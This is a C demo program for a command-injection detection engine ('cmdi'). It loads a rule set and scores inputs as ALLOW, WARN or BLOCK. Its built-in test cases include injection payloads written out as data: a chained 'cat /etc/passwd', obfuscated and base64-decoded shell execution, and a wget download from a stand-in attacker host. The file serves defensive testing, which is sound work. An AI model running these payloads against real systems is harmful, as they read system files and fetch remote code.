/*
 * demo/cmdi_demo.c — cmdi 命令注入检测引擎演示程序（仅依赖公共 API include/cmdi.h）
 *
 * 构建与运行：
 *   make demo                                        # 内置演示用例
 *   ./build/cmdi_demo -r rules/cmdi_rules.blob       # 同上
 *   ./build/cmdi_demo -r rules/cmdi_rules.blob -i    # 交互模式（:q 退出）
 *   ./build/cmdi_demo -r rules/cmdi_rules.blob -e '127.0.0.1; cat /etc/passwd'
 *   ./build/cmdi_demo -r rules/cmdi_rules.blob -f payloads.txt
 *
 * 演示程序只做“检测结果展示”：调用 cmdi_ruleset_load_file → cmdi_eval →
 * 按 score 映射为 ALLOW/WARN/BLOCK（60 告警、100 拦截），不做任何协议解析。
 */
#define _POSIX_C_SOURCE 200809L
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>

#include "cmdi.h"

#define WARN_SCORE    60u
#define BLOCK_SCORE   100u
#define LINE_MAX_LEN  4096
#define PREVIEW_MAX   192

typedef struct {
    const char *input;
    int         want; /* 0=ALLOW, 1=WARN, 2=BLOCK */
} DemoCase;

static const DemoCase SHOWCASE[] = {
    { "127.0.0.1; cat /etc/passwd",                       2 },
    { "$'\\143\\141\\164' /etc/passwd",                    2 },
    { "echo aWQ= | base64 -d | sh",                       2 },
    { "c${x}at /etc/passwd",                              2 },
    { "wget http://evil.example/x -O /tmp/x",             2 },
    { "whoami",                                           1 },
    { "127.0.0.1;wh``oami",                               1 },
    { "sudo cat /etc/hosts",                              0 },
    { "curl http://cdn.example/logo.png",                 0 },
    { "python -c \"print('hello')\"",                     0 }
};

static uint64_t now_ns(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ull + (uint64_t)ts.tv_nsec;
}

static const char *verdict_of(uint16_t score) {
    if (score >= BLOCK_SCORE) return "BLOCK";
    if (score >= WARN_SCORE) return "WARN";
    return "ALLOW";
}

static const char *color_of(uint16_t score) {
    if (score >= BLOCK_SCORE) return "\x1b[1;31m";
    if (score >= WARN_SCORE) return "\x1b[1;33m";
    return "\x1b[1;32m";
}

static int class_of(uint16_t score) {
    if (score >= BLOCK_SCORE) return 2;
    if (score >= WARN_SCORE) return 1;
    return 0;
}

/* 把不可见字符渲染为可见转义，避免终端输出被换行/控制字节打乱 */
static void preview(const char *s, char *out, size_t cap) {
    size_t n = 0;
    for (size_t i = 0; s[i] && n + 2 < cap; i++) {
        unsigned char c = (unsigned char)s[i];
        if (c == '\n') { out[n++] = '\\'; out[n++] = 'n'; }
        else if (c == '\r') { out[n++] = '\\'; out[n++] = 'r'; }
        else if (c == '\t') { out[n++] = '\\'; out[n++] = 't'; }
        else if (c < 0x20 || c >= 0x7f) out[n++] = '?';
        else out[n++] = (char)c;
    }
    out[n] = '\0';
}

/* 语法特征位图转可读名称（如 VAR_SPLICE|ANSI_DECODE） */
static void fmt_syntax(uint16_t syn, char *out, size_t cap) {
    static const struct { uint16_t bit; const char *name; } NAMES[] = {
        { CMDI_SYN_KEYWORD, "KEYWORD" }, { CMDI_SYN_ASSIGN, "ASSIGN" },
        { CMDI_SYN_ANSI_DECODE, "ANSI_DECODE" }, { CMDI_SYN_VAR_SPLICE, "VAR_SPLICE" },
        { CMDI_SYN_VAR_CMD, "VAR_CMD" }, { CMDI_SYN_WIN_VAR, "WIN_VAR" },
        { CMDI_SYN_BASE64, "BASE64" }, { CMDI_SYN_DECODE_DEPTH, "DECODE_DEPTH" },
        { CMDI_SYN_UNKNOWN_CMD, "UNKNOWN_CMD" }, { CMDI_SYN_ESCAPE_DECODE, "ESCAPE_DECODE" },
        { CMDI_SYN_VAR_EXPAND, "VAR_EXPAND" }, { CMDI_SYN_HEX_DECODE, "HEX_DECODE" }
    };
    size_t n = 0;
    out[0] = '\0';
    for (size_t i = 0; i < sizeof NAMES / sizeof NAMES[0]; i++) {
        if (!(syn & NAMES[i].bit)) continue;
        int w = snprintf(out + n, cap - n, "%s%s", n ? "|" : "", NAMES[i].name);
        if (w < 0 || (size_t)w >= cap - n) break;
        n += (size_t)w;
    }
    if (n == 0) snprintf(out, cap, "-");
}

static void report_one(const cmdi_result_t *r, const char *payload, bool color) {
    char pv[PREVIEW_MAX], syn[160];
    preview(payload, pv, sizeof pv);
    fmt_syntax(r->syntax, syn, sizeof syn);
    const char *c = color ? color_of(r->score) : "";
    const char *z = color ? "\x1b[0m" : "";
    printf("%s%-5s%s %-8s score=%-3u cmd=%-10s reason=%-28s syn=%s | %s\n",
           c, verdict_of(r->score), z, cmdi_level_name(r->level), (unsigned)r->score,
           r->matched_cmd[0] ? r->matched_cmd : "-",
           r->reason ? r->reason : "-", syn, pv);
}

static void eval_print(const cmdi_ruleset_t *rs, const char *line, bool color) {
    cmdi_result_t r;
    cmdi_eval(rs, line, strlen(line), &r);
    report_one(&r, line, color);
}

static void strip_eol(char *s) {
    size_t n = strlen(s);
    while (n > 0 && (s[n - 1] == '\n' || s[n - 1] == '\r')) s[--n] = '\0';
}

static int run_showcase(const cmdi_ruleset_t *rs, bool color) {
    cmdi_minfo_t mi;
    memset(&mi, 0, sizeof mi);
    (void)cmdi_ruleset_info(rs, &mi);
    printf("cmdi demo | engine %s | api %u | rules %u | checksum 0x%08x\n\n",
           cmdi_version(), cmdi_api_version(), mi.rule_count, mi.checksum);
    const size_t total = sizeof SHOWCASE / sizeof SHOWCASE[0];
    enum { REPS = 64 };
    size_t pass = 0;
    uint64_t eval_ns = 0;
    for (size_t i = 0; i < total; i++) {
        const DemoCase *dc = &SHOWCASE[i];
        cmdi_result_t r;
        size_t len = strlen(dc->input);
        uint64_t t0 = now_ns();
        for (int rep = 0; rep < REPS; rep++) cmdi_eval(rs, dc->input, len, &r);
        eval_ns += now_ns() - t0;
        bool ok = (class_of(r.score) == dc->want);
        if (ok) pass++;
        const char *mark = color ? (ok ? "\x1b[1;32m" : "\x1b[1;31m") : "";
        const char *zero = color ? "\x1b[0m" : "";
        printf("%s[%s]%s ", mark, ok ? "PASS" : "FAIL", zero);
        report_one(&r, dc->input, color);
    }
    double avg = (total && REPS) ? (double)eval_ns / (double)(total * REPS) : 0.0;
    printf("\n%zu/%zu cases passed | avg %.0f ns/eval\n", pass, total, avg);
    return pass == total ? 0 : 1;
}

static int run_repl(const cmdi_ruleset_t *rs, bool color) {
    bool tty = isatty(STDIN_FILENO) != 0;
    char line[LINE_MAX_LEN];
    if (tty) printf("cmdi interactive demo — 每行输入一段待检测文本，:q 退出\n");
    for (;;) {
        if (tty) { fputs("cmdi> ", stdout); fflush(stdout); }
        if (!fgets(line, sizeof line, stdin)) break;
        strip_eol(line);
        if (line[0] == '\0') continue;
        if (strcmp(line, ":q") == 0 || strcmp(line, "quit") == 0 || strcmp(line, "exit") == 0) break;
        eval_print(rs, line, color);
    }
    return 0;
}

static int run_file(const cmdi_ruleset_t *rs, const char *path, bool color) {
    FILE *fp = fopen(path, "r");
    if (!fp) {
        fprintf(stderr, "cannot open %s\n", path);
        return 1;
    }
    char line[LINE_MAX_LEN];
    while (fgets(line, sizeof line, fp)) {
        strip_eol(line);
        if (line[0] && line[0] != '#') eval_print(rs, line, color);
    }
    fclose(fp);
    return 0;
}

static void usage(const char *p) {
    fprintf(stderr,
            "usage: %s [-r <rules.blob>] [mode]\n"
            "  (no mode)        run built-in showcase cases\n"
            "  -i               interactive mode (one payload per line, :q to quit)\n"
            "  -e <payload>     evaluate one payload\n"
            "  -f <file>        evaluate one payload per line from file\n"
            "default rules blob: rules/cmdi_rules.blob\n", p);
}

int main(int argc, char **argv) {
    const char *blob = "rules/cmdi_rules.blob";
    int i = 1;
    if (i + 1 < argc && strcmp(argv[i], "-r") == 0) {
        blob = argv[i + 1];
        i += 2;
    }
    const char *mode = (i < argc) ? argv[i] : "";
    if (strcmp(mode, "-h") == 0 || strcmp(mode, "--help") == 0) {
        usage(argv[0]);
        return 0;
    }
    bool with_arg = (strcmp(mode, "-e") == 0 || strcmp(mode, "-f") == 0);
    if (with_arg && i + 1 >= argc) { usage(argv[0]); return 2; }
    if (!with_arg && strcmp(mode, "") != 0 && strcmp(mode, "-i") != 0) {
        usage(argv[0]);
        return 2;
    }

    cmdi_ruleset_t *rs = NULL;
    cmdi_status_t st = cmdi_ruleset_load_file(blob, &rs);
    if (st != CMDI_OK) {
        fprintf(stderr, "load %s failed: %s\n", blob, cmdi_status_str(st));
        return 1;
    }
    bool color = isatty(STDOUT_FILENO) != 0;
    int rc = 0;
    if (strcmp(mode, "-i") == 0) rc = run_repl(rs, color);
    else if (strcmp(mode, "-e") == 0) eval_print(rs, argv[i + 1], color);
    else if (strcmp(mode, "-f") == 0) rc = run_file(rs, argv[i + 1], color);
    else rc = run_showcase(rs, color);
    cmdi_ruleset_free(rs);
    return rc;
}
